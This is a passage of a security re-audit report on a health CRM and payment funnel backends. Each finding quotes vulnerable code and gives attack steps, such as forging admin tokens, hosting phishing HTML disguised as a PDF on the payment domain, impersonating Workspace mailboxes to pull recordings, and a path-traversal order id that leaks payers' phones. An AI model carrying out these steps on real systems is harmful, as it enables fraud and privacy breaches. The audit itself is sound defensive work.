- Keep a per-IP limit plus a looser global cap, for example 100 per 15 minutes.
- Or key on `req.get('x-real-ip')`, which nginx sets from `$remote_addr`.

#### D-N26-3 — SPL admin tokens are signed with a key derived from the master `ADMIN_TOKEN`, and still verify when no admin password is set
**Severity: low.** 199-funnel-backend only. New in 679f04a.

**Description.**
- The token signing key is `sha256("spl-admin|" + ADMIN_TOKEN + "|" + SPL_ADMIN_PASSWORD_HASH)`.
- `requireAuth` checks only the HMAC and the expiry. It does not check that a password is configured.
- When `SPL_ADMIN_PASSWORD_HASH` is unset, `/login` answers 503 (feature "off"). But `verifyToken` still accepts tokens signed with `sha256("spl-admin|" + ADMIN_TOKEN + "|")`, so anyone who holds `ADMIN_TOKEN` can mint one.
- Last audit's live check found that value is 13 characters and identical across all four backends.
- It also ties a second feature to keeping the master admin token on a public funnel process, which works against the FUN-10 fix (remove `ADMIN_TOKEN` from the funnels).

The impact is small: the token only unlocks `GET/PUT /api/spl-admin/box` (the "appointments remaining" number shown to visitors) and the aggregate `/stats` counts.

**Code.** 199-funnel-backend/src/routes/splAdmin.js:37-39 and :72-76:
```js
function signingKey() {
  return crypto.createHash('sha256').update(`spl-admin|${config.adminToken}|${passwordHash()}`).digest()
}
```
```js
function requireAuth(req, res, next) {
  const token = (req.get('authorization') || '').replace(/^Bearer\s+/i, '')
  if (!verifyToken(token)) return res.status(401).json({ error: 'login required' })
  next()
}
```

**Trigger.** On a box where `SPL_ADMIN_PASSWORD_HASH` is unset (feature thought disabled), a former super-admin, or anyone who learned `ADMIN_TOKEN`:
1. computes `key = sha256("spl-admin|<ADMIN_TOKEN>|")` and `body = base64url({"exp": <future>})`;
2. sends `PUT /api/spl-admin/box {"remaining":0}`.

The public SPL page then shows "full" or "closed" and stops bookings.

**Fix.**
- Use a dedicated `SPL_ADMIN_TOKEN_SECRET` of at least 32 random bytes, and refuse to start or verify if it is shorter.
- Make `requireAuth` return 503/401 when `passwordHash()` is empty.
- Then remove `adminToken` from the funnel configs, as FUN-10 recommends.

#### D-N26-4 — `/api/spl/availability?v=` lets anyone fake the SPL admin's "live visitors" number
**Severity: low.** 199-funnel-backend only. New in 679f04a.

**Description.** Any string of 8–40 alphanumerics counts as a live visitor for 20 s. The map is pruned only once it passes 50,000 entries, so a script can show the admin tens of thousands of "live" people. Memory grows with the request rate times 20 s. There is no rate limit (FUN-5).

**Code.** splAdmin.js:164-169 and :198-199:
```js
const VID_RE = /^[a-z0-9]{8,40}$/i
function noteVisitor(v) {
  if (!VID_RE.test(String(v || ''))) return
  if (seen.size > 50_000) pruneVisitors()
  seen.set(v, Date.now())
}
```
```js
splPublicRouter.get('/availability', ah(async (req, res) => {
  noteVisitor(req.query.v)
```

**Trigger.** Run `for i in 1..N: GET /api/spl/availability?v=<random 12 chars>` every few seconds. The admin's `/stats` then reports `live: N`, and decisions about the scarcity box are made on false numbers.

**Fix.**
- Cap the counted visitors per client IP (after fixing `trust proxy`), for example one id per IP.
- Hard-cap the map size.
- Label the number as an estimate.

#### D-N26-5 — `/media/:id` serves any stored content type, including HTML and SVG, on the public payment domains, with `public` caching and no `nosniff`
**Severity: low** on its own, because no public upload route exists in the funnels. It becomes part of H2/H8 once private or HTML rows exist. All three backends.

**Description.** `serveMedia` echoes the row's `mimetype` as `Content-Type`. It sends no `X-Content-Type-Options: nosniff` and no `Content-Disposition: attachment`, and it marks every response `Cache-Control: public, max-age=3600`.

Any `text/html` or `image/svg+xml` row in the shared `media` table therefore renders as an active page on the public funnel domains (consult.doctorfarmer.org, 1to1consult.myhealthschool.in, the squeeze sites), whose origins are the ones customers pay on. H8 already shows staff can upload `text/html` "PDFs" through Query, Chat and Pay Support. Through the funnel route those same rows are reachable by anyone (H2), and they look like they come from the payment site, for example a fake "complete your payment" page.

The `public` cache header also lets any shared cache keep private selfies and payment screenshots.

**Code.** 199-funnel-backend/src/lib/storage.js:155-161 and :166-171 (identical in all three):
```js
    res.writeHead(206, {
      'Content-Type': mimetype,
      'Accept-Ranges': 'bytes',
      'Content-Range': `bytes ${start}-${end}/${size}`,
      'Content-Length': len,
      'Cache-Control': 'public, max-age=3600',
    })
```
```js
  res.writeHead(200, {
    'Content-Type': mimetype,
    'Accept-Ranges': 'bytes',
    'Content-Length': size,
    'Cache-Control': 'public, max-age=3600',
  })
```

**Trigger.**
1. A staff member, or anyone with a staff token (C1/H4), uploads an HTML file named `x.pdf` in the admin chat.
2. Its sequential media id is then served at `https://consult.doctorfarmer.org/media/<id>` as `text/html`.
3. The page is sent to customers as a "payment link".

**Fix.** This is the same change as H2.
- Select `kind` and serve only an allow-list (`video`, `thumb`, `report`).
- Only serve `image/(jpeg|png|webp|gif)`, `video/(mp4|webm)` and `audio/*` content types, and send `X-Content-Type-Options: nosniff`.
- Send `Content-Disposition: attachment` for anything else.

---

### Areas checked with no issue

- **Schema-guard hook (new, db.js:48 + lib/schema-guard.js, identical in all three).**
  - It skips only statements whose text *starts with* `CREATE TABLE|INDEX … IF NOT EXISTS`, `ALTER TABLE … ADD COLUMN IF NOT EXISTS` or `… ALTER COLUMN … DROP NOT NULL`.
  - Every such statement in the funnels is a constant string; no request data reaches `query()` text.
  - The "is it missing?" look-up is parameterised (`to_regclass($1)` / `pg_attribute`) and wrapped in try/catch.
  - The skipped `ALTER`/`CREATE INDEX` in `insertArrival` and `ensureMediaSchema` fall back safely; the arrival is still written without `visitor_id` if the column is absent.
  - `RUNTIME_DDL=on` is an env-only switch.
- **SPL admin auth primitives (splAdmin.js).**
  - The password hash is scrypt with `timingSafeEqual` and a length check.
  - The token is HMAC-SHA256 over a JSON `{exp}` body with a 12 h expiry and a constant-time compare.
  - The 503 when no hash is set is correct for `/login` (see D-N26-3 for `requireAuth`).
  - `PUT /box` validates `remaining` as an integer from 0 to 100 and `closesAt` as an ISO date.
  - `/stats` returns only aggregate counts behind auth; `SPLWEB_SQL` is a fixed literal.
  - The public `/availability` returns numbers only.
- **SPL price change (6c2a097):** the default is now 19900 paise. Correct, and the order amount still comes from server config, never from the body (aside from FUN-8's host selection).
- **SQL injection:** every query is parameterised. Interpolations are constant or whitelisted: leads.js `${flag}` comes from a fixed map; `${ARRIVAL_COLS}`; `SPLWEB_SQL`; funnel-backend `MHS50_WHERE` / `NEW199_SINCE` are literals.
- **Google Sheets:** `valueInputOption=RAW`, so no formula injection.
- **Meta CAPI:** phone and e-mail are hashed; the client IP is the last X-Forwarded-For hop; SPL leads send nothing.
- **Global error handler** returns a generic `server error`. Upstream errors leak only via FUN-11.
- **CORS:** an explicit origin list. Not a boundary anyway, because the endpoints use no cookies.
- **Slot hold / seat claim concurrency:** `FOR UPDATE SKIP LOCKED` and guarded `UPDATE … WHERE status='pending'`.
- **WATI and Whapi senders:** fixed or env-configured base URLs, digits-only phone in the query string, and the message text URL-encoded.
- **`recentCapturedPaymentForPhone`:** the time window is bounded server-side (`Math.max(sinceEpoch - 300, windowFrom)`) and it requires `minAmountPaise`. A user-supplied `since` cannot widen it.
- **Hardcoded secrets:** none in `src/`. The only literal default is the internal alert phone (config.js:88), which is not a secret.
- **Dead admin.js:** re-read in full; it is unchanged and unreachable. Its risks if re-mounted are as described in FUN-10.

### Not checked

- Live prod `.env` values: `RAZORPAY_WEBHOOK_SECRET`, `WATI_WEBHOOK_TOKEN`, `SQUEEZE_TEST_PRICE_PAISE`, `SPL_WEBINAR_PRICE_PAISE`, `SPL_ADMIN_PASSWORD_HASH` and the `ADMIN_TOKEN` length. The rules allow no prod access. These decide whether C2 and FUN-7 are live today, and whether the H1 ₹1 path exists.
- nginx configs for consult.doctorfarmer.org, doctorfarmer.org and mycare/myjourney: they are not in the repo.
- Whether Razorpay's refund endpoint accepts an extra `currency` field. This decides whether D-N26-1 can issue refunds.

---

## B-E. E — Webhooks, integrations, jobs, storage, Ad Farmer

## E — Inbound webhooks, outbound integrations, background jobs, file storage, Ad Farmer (re-audit 26 Nov 2026)

Code: read-only clone of `main` at **652b437** (`scratchpad/audit-main`). Static reading only; no network, no DB.
Prior report: `docs/security/2026-11-21-security-audit.md` lines 1893–2154 (E-1..E-10), summary H7, V2 #8, V3 #3.

No real credential was met in the files read. (Non-secret identifiers only: the Organic Google Sheet ID default in `lib/organic.js:19`, the default alert phone in `config.js:76`, the Workspace domain name in `lib/google-meet.js:23`.)

### Files read

**Diffed against 3e7a26d, then read in full** (`git diff --stat 3e7a26d main` for the area: `lib/google-meet.js` new, `lib/meet-match.js` new, `lib/meet-recordings.js` new, `lib/schema-guard.js` new, `lib/tagmango.js`, `lib/repeat-leads.js`, `lib/lead-sheet-import.js`, `lib/sheet-import.js`, `lib/setter-agent.js`, `lib/storage.js`, `adfarmer/storage.js`, `adfarmer/lib/splits.js` (revenue only), `index.js`):
- admin-backend/src/index.js, config.js
- lib/: google-meet.js, meet-match.js, meet-recordings.js, schema-guard.js, tagmango.js, repeat-leads.js, storage.js, s3-media.js, setter-agent.js, hc-agent.js, cron-registry.js, converted-sync.js, google-sheets.js, organic.js, push.js, realtime.js, wati.js, whapi.js, meta-capi.js, web-insights.js, aibot-proxy.js, reg-visits.js, lead-rotation.js, plain-activity.js, settings.js, funnel.js, ah.js, holds.js, drip.js, reminders.js; lib/razorpay.js (I/O functions 1–198 checked for URL building); lib/audit.js 505–560 (auditAdfarmer); lead-sheet-import.js and sheet-import.js via the full diff plus the changed blocks.
- lib/telephony/: index.js, webhook.js, events.js, provider.mock.js, provider.smartflo.js, records.smartflo.js, tata-calls.js
- adfarmer/: app.js, auth.js, split.js, storage.js, relational-mirror.js, guard.js, queue.js, revision.js, lib/funnels.js; meta.js lines 1–200 and 560–700 (graph(), metaSettings/metaToken, preview/video).
- nadi/dashboard.js (SQL + allow-list sections; rest scanned), routes/nadi.js (auth).
- Context for reachability: routes/meet.js (full), routes/admin.js 145–360 (auth middleware, STAFF_ALLOW, ELEVATED_ROLES), 2710–2730, 13700–13740, 13930–13960; routes/push.js 1–44; routes/chat.js 29–46, 500–512; routes/watiWebhook.js 8–14; routes/mcp-tools.js 555–595; routes/tagmango-pages.js guard; admin-frontend ChatMedia.jsx 44, 467.

**Scanned for I/O / SQL / fetch / fs / eval sinks only** (unchanged since 3e7a26d apart from the 11-line revenue change in splits.js; pure data shaping, read in full by the previous reviewer): adfarmer/lib/model.js, lib/leads.js, lib/splits.js (redirectUrl 560–577 read), lib/abstats.js, lib/chatlog.js, lib/messaging.js, lib/conversions.js, rest of meta.js, lib/pennovate-import.js, lib/pennovate-sheet-sync.js. See "could not check".

---

### Prior findings re-check

`git diff 3e7a26d main` shows **no change** to `lib/telephony/*`, `lib/s3-media.js`, `lib/push.js`, `lib/organic.js`, `lib/realtime.js`, `adfarmer/app.js`, `adfarmer/auth.js`, `adfarmer/split.js`, `routes/chat.js`, `routes/queries.js`, `routes/paysupport.js`, `routes/push.js`, `routes/watiWebhook.js`, `admin-frontend/src/admin/ChatMedia.jsx`; the only `storage.js` change is an S3 client buffer size. So every prior finding is still in the code.

| ID | Old severity | Status | Evidence (current code, 652b437) |
|---|---|---|---|
| E-1 Tata/Smartflo webhook has no secret; fails open when allow-list empty | low (after V3 #3) | **OPEN** | `lib/telephony/provider.smartflo.js:50-52` `export function verifySignature(req) { const allow = (process.env.SMARTFLO_ALLOW_IPS \|\| '').split(',')...filter(Boolean); if (!allow.length) return true`. `config.js:101` `webhookSecret: process.env.SMARTFLO_WEBHOOK_SECRET \|\| '',` is still read by nothing (`grep webhookSecret` → only config.js:49/101 and payment.js:291). `lib/s3-media.js:168-169` still `const res = await fetch(c.recording_url, { signal: AbortSignal.timeout(60000) })` / `const buf = Buffer.from(await res.arrayBuffer())` (no host allow-list, no byte cap). Routes still mounted before any auth in `index.js:45-49`. Whether prod still sets SMARTFLO_ALLOW_IPS cannot be checked from code. |
| E-2 / **H7** Ad Farmer `/af/api/*` accepts any staff token | high | **OPEN** | `adfarmer/app.js:449-453` `const vslAuthOk = (req) => verifyVslToken((req.headers.authorization \|\| "").replace(/^Bearer\s+/i, ""), { adminToken: vslConfig.adminToken, staffSecret: vslConfig.staffTokenSecret, });` and `app.js:634-637` `app.use("/api", (req, res, next) => { if (vslAuthOk(req)) return next(); return res.status(401)...`. `adfarmer/auth.js:197-204` still signature-only (`return m[2] === expected;`), no role/pages/enabled/rb_viewer lookup. `PUT /api/data` → `splits.publish(...)` (`app.js:776`) and `redirectUrl` accepts any host (`lib/splits.js:560-577`). `/af` still mounted outside `adminAuthLimiter` (`index.js:199-200`). Staff tokens still the same un-expiring HMAC (`routes/admin.js:154-158`). |
| E-3 / H8 Disguised "PDF" attachment → stored XSS on admin origin | high | **OPEN** | `routes/chat.js:42-43` `const mime = f.mimetype \|\| 'application/octet-stream'` / `const id = await storeMedia('chat', f)`; `routes/chat.js:508` `res.setHeader('Content-Disposition', \`inline; ...\`)`; `lib/storage.js:111-115` stores `file.mimetype` as the served type; no `fileFilter` on any multer instance (`chat.js:29`, `queries.js:33`, `paysupport.js:26`); no `nosniff` outside `/af`. Frontend unchanged: `ChatMedia.jsx:44` `const isPdf = mime === 'application/pdf' \|\| ext === 'pdf'`, `:467` `<a href={item.url} target="_blank" ...>Open</a>`. |
| E-4 Public `/media/:id` serves admin uploads with uploader-chosen type | medium | **OPEN** | `lib/storage.js:142-143` only private kinds are refused; `:176-181` `res.writeHead(200, { 'Content-Type': mimetype, ...` ; `routes/admin.js:145` `const upload = multer({ storage: multer.memoryStorage(), limits: { fileSize: 150 * 1024 * 1024 } })` (no fileFilter) used by `/config` (`:10172`) and testimonials (`:10232`). |
| E-5 Organic sheet must be world-readable; ID hard-coded | medium | **OPEN** | `lib/organic.js:19-20` `const SHEET_ID = process.env.ORGANIC_SHEET_ID \|\| '1tJr…iPc'` / `gviz/tq?tqx=out:csv`; `:154` unauthenticated `fetch(tabUrl(tab), ...)`. (Whether the sheet is still shared "anyone with the link" is a live fact not checkable here.) |
| E-6 Unauthenticated `/af/go/:code` with no rate limit | low | **OPEN** | `adfarmer/app.js:474` `app.get("/go/:code", (req, res) => splits.handle(req, res));` ; `adfarmer/split.js:322` `const visitor = robot ? null : visitorIdFrom(req.headers.cookie) \|\| newVisitorId();` — every cookieless non-bot hit is a fresh click and a `guide_clicks` row. |
| E-7 Public re-registration clears a lead from its setter | low | **OPEN** | `lib/repeat-leads.js:447-450` `if (!dry && d.action === 'cleared') { await q(\`UPDATE leads SET assigned_user_id = NULL, pinned_at = NULL, ...\`` — still triggered by any `lead_arrivals` row from the public forms (header comment lines 4-8). |
| E-8 Push endpoint SSRF + VAPID key readable via MCP | low | **OPEN** | `routes/push.js:22` `if (!/^https:\/\//.test(endpoint) \|\| !p256dh \|\| !auth) return res.status(400)...` (any https host); `lib/push.js:89-90` `await fetch(sub.endpoint, { method: 'POST', ...`; `lib/push.js:44` key pair in `settings` row `web_push_vapid`; `routes/mcp-tools.js:561-562` `BLOCK_TABLES = new Set(['api_keys', 'oauth_tokens', 'oauth_clients'])` / `BLOCK_COL = /(^pass_\|password\|passwd\|secret\|token\|salt\|key_hash\|refresh_hash)/i` — neither `settings.value` nor `push_subscriptions` is blocked. |
| E-9 Fail-open WATI webhook / `verifyPayment` helpers | low | **OPEN (still unmounted in admin-backend)** | `routes/watiWebhook.js:10-11` `const expected = config.wati.webhookToken` / `if (expected && String(req.query.token \|\| '') !== expected) {`; `lib/razorpay.js:189-190` `export function verifyPayment(...) { if (mode === 'mock' \|\| !keySecret) return true`. `grep` finds no mount of `watiWebhook` and no caller of `verifyPayment` in `routes/admin.js` (only `paymentContact`, `orderPaymentContact` are imported, `admin.js:19`). |
| E-10 Ad Farmer / misc hardening (5 items) | low | **OPEN (all five)** | (a) `app.js:615-628` `/api/health` registered before the auth gate, returns `out.dbError = String(err.message \|\| err)`; (b) `app.js:1206-1210` `if (!/^https:\/\/docs\.google\.com\//.test(url))` … `fetch(url, { redirect: "follow" })`; (c) `auth.js:203` `return m[2] === expected;` and `routes/admin.js:158` same `===`; (d) `lib/realtime.js:67-77` tickets deleted only in `redeemTicket`, no sweep; (e) `provider.smartflo.js:89-92` still logs `'body=' + raw.slice(0, 1500)`. |

**Counts:** FIXED 0 · PARTIAL 0 · OPEN 10 (E-9 latent/unmounted).

---

### New findings

#### E-N26-1 — Any manager-level user can link ANY Workspace account to an app user, and the Meet job then impersonates it through domain-wide delegation: that person's meeting list, participant names and recordings become readable in the CRM
**Severity: high** (requires an elevated CRM role; impact reaches outside the CRM into every account of the Google Workspace)

**What's wrong**
- The Meet service account has domain-wide delegation and acts as whatever `sub` the app passes (`lib/google-meet.js:68-70`). The only check on which mailbox the app may impersonate is "ends with the Workspace domain".
- Linking a mailbox to a user is allowed for any "manager": `isManager()` is true for `req.role === 'admin'`, which every manager, assistant manager, team leader and staff org-role `admin` receives (`routes/admin.js:242` `if (ELEVATED_ROLES.includes(acc.role)) { req.role = 'admin'; req.isManager = true }`, H3), or for anyone with the `users` page grant. There is no check that the target user is a health coach, that the mailbox belongs to that person, or that the mailbox is a coach mailbox.
- The background job then lists every meeting that mailbox **organised** in the last 30 days (first pass) and every 10 minutes after, stores each recording's participant names, and leaves non-consult recordings as "unmatched" for managers. A manager can "assign" any unmatched recording to any lead, which copies the Drive video into S3 and returns a 3-hour signed link.

**Code**
`routes/meet.js:26-32`:
```js
function isManager(req) {
  if (req.role === 'admin') return true
  const p = req.pages
  if (Array.isArray(p)) return p.includes('users')
  return Boolean(p && p.users && p.users.view)
}
const mustManage = (req, res, next) => (isManager(req) ? next() : res.status(403).json({ error: 'not allowed' }))
```
`routes/meet.js:69-79, 84-87`:
```js
meetRouter.put('/accounts/:userId', mustManage, ah(async (req, res) => {
  const id = Number(req.params.userId) || 0
  const { rows: [u] } = await query(`SELECT id FROM users WHERE id = $1`, [id])
  if (!u) return res.status(404).json({ error: 'No such user' })
  const raw = String(req.body?.email || '').trim()
  ...
  let ok
  try { ok = await checkAccount(raw) } catch (e) { return send(res, e) }
  ...
    `INSERT INTO meet_accounts (user_id, google_email, checked_at, updated_by, updated_at) VALUES ($1, $2, now(), $3, now())
     ON CONFLICT (user_id) DO UPDATE SET google_email = EXCLUDED.google_email, ...
```
`lib/google-meet.js:94-99` (the only restriction):
```js
export async function checkAccount(email) {
  const e = String(email || '').trim().toLowerCase()
  if (!/^[^@\s]+@[^@\s]+$/.test(e)) throw new MeetError('Enter a Google email address.', { status: 400 })
  if (!e.endsWith(`@${meetDomain()}`)) throw new MeetError(`Use the coach's @${meetDomain()} account — the app can only act for that Workspace.`, { status: 400 })
  tokens.delete(e)
  await tokenFor(e)
```
`lib/google-meet.js:16-21` (scopes granted for every impersonated mailbox):
```js
export const MEET_SCOPES = [
  'https://www.googleapis.com/auth/meetings.space.created',   // create rooms as the coach
  'https://www.googleapis.com/auth/meetings.space.readonly',  // read meetings, recordings, participants
  'https://www.googleapis.com/auth/calendar.events',          // (spare — calendar entries later)
  'https://www.googleapis.com/auth/drive.meet.readonly',      // read ONLY Meet-made Drive files
]
```
`lib/meet-recordings.js:254-258` (every linked, enabled user is watched, coach or not):
```js
  const sinceIso = new Date(Date.now() - (lookedBackFar ? 2 : 30) * 24 * 3600 * 1000).toISOString()
  const { rows: accs } = await query(
    `SELECT a.user_id, a.google_email, u.name AS coach_name
       FROM meet_accounts a JOIN users u ON u.id = a.user_id
      WHERE u.enabled IS NOT FALSE`)
```
`routes/meet.js:174-184` (assign any unmatched recording to any lead → S3 copy):
```js
meetRouter.post('/recordings/:id/assign', mustManage, ah(async (req, res) => {
  ...
    `UPDATE meet_recordings SET lead_phone = $2, match_kind = 'manual', updated_at = now()
      WHERE id = $1 AND status IN ('unmatched','failed') RETURNING id`, [id, lead.phone])
  ...
  copyRecording(id).catch(() => {})
```
`lib/meet-recordings.js:295-296` (signed link handed back on GET /meet/lead/:phone):
```js
  return Promise.all(rows.map(async ({ s3_key: key, ...r }) => ({
    ...r, url: key && r.status === 'copied' && s3Enabled() ? await s3SignedUrl(key, 3 * 3600) : null,
```

**Scenario**
1. A team leader (elevated to `req.role='admin'`) calls `PUT /api/admin/meet/accounts/<their own user id>` with `{"email":"ceo@<workspace domain>"}`. `checkAccount` succeeds because the delegated token works for every domain mailbox.
2. Within 10 minutes the `meet-recordings` job (prod has `ENABLE_MEET_SYNC=true`, Meet "ON in PROD" per release notes) lists the CEO's conference records for the last 30 days. Each finished recording is inserted with its participant list; none match a lead of the team leader, so they become `unmatched`.
3. `GET /api/admin/meet/unmatched` shows the team leader every one of those meetings with times and attendee names.
4. `POST /api/admin/meet/recordings/<id>/assign {"phone":"<any lead>"}` copies the CEO's recording from Drive into S3; `GET /api/admin/meet/lead/<that phone>` returns a signed URL to watch/download it. New meetings keep arriving every 10 minutes until the link is removed.
5. The same works against HR, finance or other coaches' mailboxes. If C1 (6-digit staff secret) has not been rotated, an outsider who forges a manager token can do it too.

The write is recorded in Audit Logs (`auditRequests`) and `meet_accounts.updated_by`, so it is detectable after the fact, not prevented.

**Fix**
1. Only the super admin (ADMIN_TOKEN) may link or change a Meet account; or require a separate explicit grant, not `req.role === 'admin'`.
2. Allow linking only to users with `role = 'health_coach'` (and refuse elevated roles), and keep an explicit allow-list of coach mailboxes in env/config (e.g. `GOOGLE_MEET_ALLOWED_ACCOUNTS`), checked again in `syncOnce` before impersonating.
3. In Google Workspace Admin, restrict the service account's delegation to an OU/group containing only coach accounts if possible, and drop the unused `calendar.events` scope (see E-N26-2).
4. Store participant names only for recordings that were matched to a lead; drop metadata of non-consult meetings (or record only "N participants").

#### E-N26-2 — The Meet delegation key grants org-wide calendar write and Meet-Drive read, more than the feature uses
**Severity: low** (hardening; raises the blast radius of a key leak or of E-N26-1)

**Code** — `lib/google-meet.js:16-21` (quoted above): `calendar.events` is requested "(spare — calendar entries later)" and is used nowhere (`grep calendar` in lib/routes finds only this line). `lib/google-meet.js:30-32` reads the key from `GOOGLE_MEET_SA_FILE` or `GOOGLE_MEET_SA_JSON`.

**Scenario** — anyone who obtains the key file from the prod box (shared box, passwordless sudo, see prior "Live system" table) can create/modify calendar events and read Meet recordings for every mailbox in the Workspace, not only coaches.

**Fix** — remove `calendar.events` from both `MEET_SCOPES` and the Workspace delegation entry until it is needed; keep the key file `chmod 600` owned by the app user; prefer `GOOGLE_MEET_SA_FILE` over an env JSON (env is visible in `/proc/<pid>/environ` and pm2 dumps).

#### E-N26-3 — SMS CRM sync wipes the mirror tables whenever SMS returns an empty or short answer, outside a transaction
**Severity: low** (mirror data; self-heals on the next good run; affects Accounts / Operations / refund-freeze figures for ≥10 minutes)

**Code** — `lib/tagmango.js:510-511`:
```js
  const { rows, hist, pays } = await (smsSource() === 'api' ? readSmsApi : readSmsDb)(tails)
  await query(`DELETE FROM sms_students WHERE NOT (phone_tail = ANY($1::text[]))`, [rows.map((r) => r.phone_tail)])
```
`lib/tagmango.js:568`:
```js
  await query(`DELETE FROM sms_payments WHERE phone_tail = ANY($1::text[])`, [tails])
```
`readSmsApi` trusts whatever pages come back (`lib/tagmango.js:330-337`): a 200 with `data: []` (SMS-side bug, a key whose scope changed, a cursor glitch) yields `rows = []`.

**Scenario** — the SMS API returns an empty `customers` page with 200 for one run. Every `sms_students` row is deleted, and every converted student's `sms_payments` rows are deleted and not re-inserted; refund/freeze marks and SMS payments disappear from the Accounts/Operations pages (and anything that counts refunds from them) until a later run succeeds. The DELETE and INSERTs run as separate statements, so a crash between them has the same effect.

**Fix** — run the delete+insert for each table in one transaction, and refuse to replace when the new set is empty or less than half the existing one (the same "keeps at least half" guard Ad Farmer uses in `adfarmer/app.js:851-876`), logging the refusal to the cron run.

#### E-N26-4 — Consult-recording S3 keys carry the patient's phone number
**Severity: low** (privacy hardening)

**Code** — `lib/meet-recordings.js:79-83`:
```js
function recordingKey(r) {
  const d = r.start_at ? new Date(r.start_at) : new Date()
  const phone = String(r.lead_phone || 'x').replace(/\D/g, '') || 'x'
  return `consult-recordings/${d.getUTCFullYear()}/${pad(d.getUTCMonth() + 1)}/${phone}_c${r.coach_id || 0}_${r.id}.mp4`
}
```
The key is the path of every signed URL given to a browser (`s3SignedUrl(key, 3 * 3600)`), so the patient phone appears in browser history, proxy logs, S3 access logs and any copied link. (Call recordings use `recordings/YYYY/MM/<id>.mp3`, without a phone.)

**Fix** — use `newKey('consult-recordings', 'mp4')` (random) or `<row id>.mp4`; keep the phone only in the DB row. Optionally add `ResponseContentDisposition: attachment` and a shorter TTL (e.g. 30 min) for consult videos.

#### E-N26-5 — Razorpay helpers still put stored ids into the API path unvalidated (same pattern as C3), reachable from the admin Leads load
**Severity: low** (in admin-backend the ids come from the DB, not the request)

**Code** — `lib/razorpay.js:163-166`:
```js
export async function paymentContact(paymentId) {
  if (isMock() || !paymentId) return null
  const auth = Buffer.from(`${keyId}:${keySecret}`).toString('base64')
  const res = await fetch(`https://api.razorpay.com/v1/payments/${paymentId}`, {
```
`lib/razorpay.js:175-178`:
```js
export async function orderPaymentContact(orderId) {
  if (isMock() || !orderId || String(orderId).startsWith('mock_')) return null
  ...
  const res = await fetch(`https://api.razorpay.com/v1/orders/${orderId}/payments`, {
```
Called unattended after every Leads load (`routes/admin.js:2716-2725`) for paid leads with no `payment_phone`, and the answer is written to `leads.payment_phone`.

**Scenario** — if a funnel path (C2 forged webhook while `RAZORPAY_WEBHOOK_SECRET` is empty, or C3 if not fixed) can store a crafted `rzp_order_id` such as `../payments?count=1&skip=7#` on a paid lead, the next admin Leads load calls `/v1/orders/../payments?count=1&skip=7#/payments` → `/v1/payments?count=1&skip=7`, takes `items[0].contact` and saves **another payer's phone** as this lead's pay phone, visible to staff. Low impact, but it is the C3 primitive living on in a shared helper (the same file is copied into the funnel backends).

**Fix** — validate before use: `^pay_[A-Za-z0-9]{14}$` / `^order_[A-Za-z0-9]{14}$`, `encodeURIComponent` the segment, and check the returned payment's `order_id`/`id` matches.

---

### Areas checked with no issue

- **New Meet code, outbound URLs:** every Google URL is built from fixed hosts; path parts come from Google's own responses (`conf.name`, `p.name`) or are `encodeURIComponent`ed (`getSpace`, `driveFile`). `meetingCodeOf` (`google-meet.js:129-133`) only accepts `xxx-xxxx-xxx`. Drive → S3 is streamed (`driveFile` returns `Readable.fromWeb`, `s3Put` with `ContentLength`), no whole-file buffering. Tokens are cached per mailbox and never returned.
- **Meet access for coaches:** `/meet/lead/:phone*` is on `STAFF_ALLOW` (`admin.js:292`) but each handler checks `mayTouch` = own `hc_user_id` or manager (`meet.js:49, 95, 113, 143`). `/meet/accounts/*`, `/unmatched`, `/assign`, `/ignore`, `/sync` are not on STAFF_ALLOW and also `mustManage`. Recording links are signed per object, 3 h; `consult-recordings/` is not under the public `/media/s3/` prefixes (`s3-media.js:79, 83`).
- **Meet job concurrency / retention:** single pass guard (`meet-recordings.js:245-249`), copy claim by status update (`:88-91`), 90-day purge marks rows `expired` so they are never re-copied (`:230-242`). App-made rooms are matched by space id, not names.
- **SMS / TagMango:** keys only from env, sent only to fixed hosts (`SMS_API_URL`, `TAGMANGO_BASE` env-overridable by the operator only); all writes are bind parameters via `jsonb_to_recordset`; the manual "Sync now" is admin-only (`tagmango-pages.js:19`); the 10-minute SMS job and the 3-hour full sync never overlap (`runSmsSync` checks `status.running`, `syncSms` chains).
- **Repeat leads (new stranded pass, a850390):** pg advisory lock + `_running`, one decision row per arrival (`UNIQUE arrival_id`), stranded pass only rewrites `lead_repeats` rows, never `leads`. No new public trigger beyond E-7.
- **Lead upload changes:** imports are admin-only (`admin.js:13723`), the picked funnel is allow-listed (`pickedUploadFunnel`, `admin.js:13671`), approved sales are locked (`lead-sheet-import.js` `LOCKED`), uploads and the ₹199 sheet import never set `converted` any more.
- **Schema guard (7efea32):** `db.js:59` skips only `CREATE … IF NOT EXISTS` / `ADD COLUMN IF NOT EXISTS` / `DROP NOT NULL` forms; lookups use bind parameters (`schema-guard.js:51-53`). No injection surface.
- **Ad Farmer document writes:** unchanged — serialised queue, revision check, gut guards, funnel ids regex-validated, restore keys allow-listed; relational mirror table names are constants.
- **NADI module:** separate key (≥32 chars, SHA-256 + `timingSafeEqual`, `routes/nadi.js:91-98`), GET-only, rate-limited per key hash, `BEGIN READ ONLY` + 5 s timeout, only constant SQL with `$1/$2` dates, response key deny-list (`dashboard.js` FORBIDDEN_KEY) and small-count suppression.
- **SQL injection:** all dynamic SQL in the area still interpolates only constants (column maps, `RECORDING_DAYS`, `MEET_RECORDING_DAYS`, `CREDIT_SINCE`, `HISTORY_FROM`); user/webhook/upstream values are bind parameters.
- **S3 public routes:** `/media/s3/photos/…` regex + no `..`; `/media/s3/static/…` resolved and prefix-checked; recordings and private media keys unreachable.
- **Background job gating:** every job that writes prod data is gated to one server by env (`ENABLE_AUTO_ASSIGN`, `ENABLE_MEET_SYNC`, `ENABLE_SMS_SYNC`, `ENABLE_HC_AGENT`, `ENABLE_MEDIA_RETENTION`), and the in-app agents additionally require their ON switch.

### Could not check

- Live env on prod: whether `SMARTFLO_ALLOW_IPS` is still set (E-1), whether the Organic sheet is still public (E-5), whether `ENABLE_MEET_SYNC=true`, and what the Workspace delegation entry actually allows (E-N26-1/2 assume it matches `MEET_SCOPES`).
- Google Meet API semantics were taken from the code's own comments (conference records listed for the impersonated organiser; recordings in the organiser's Drive); not verified against Google.
- "Funnel switch" (Settings → Funnel Forms) is **not in main 652b437** (no such code in the clone; memory says LOCAL ONLY), so it was not audited.
- Ad Farmer `lib/model.js`, `lib/leads.js`, `lib/splits.js`, `lib/abstats.js`, `lib/chatlog.js`, `lib/messaging.js`, `lib/conversions.js`, the rest of `meta.js`, `lib/pennovate-import.js`, `lib/pennovate-sheet-sync.js` were sink-scanned, not re-read line by line (unchanged since 3e7a26d except an 11-line revenue tally in splits.js, which was read).
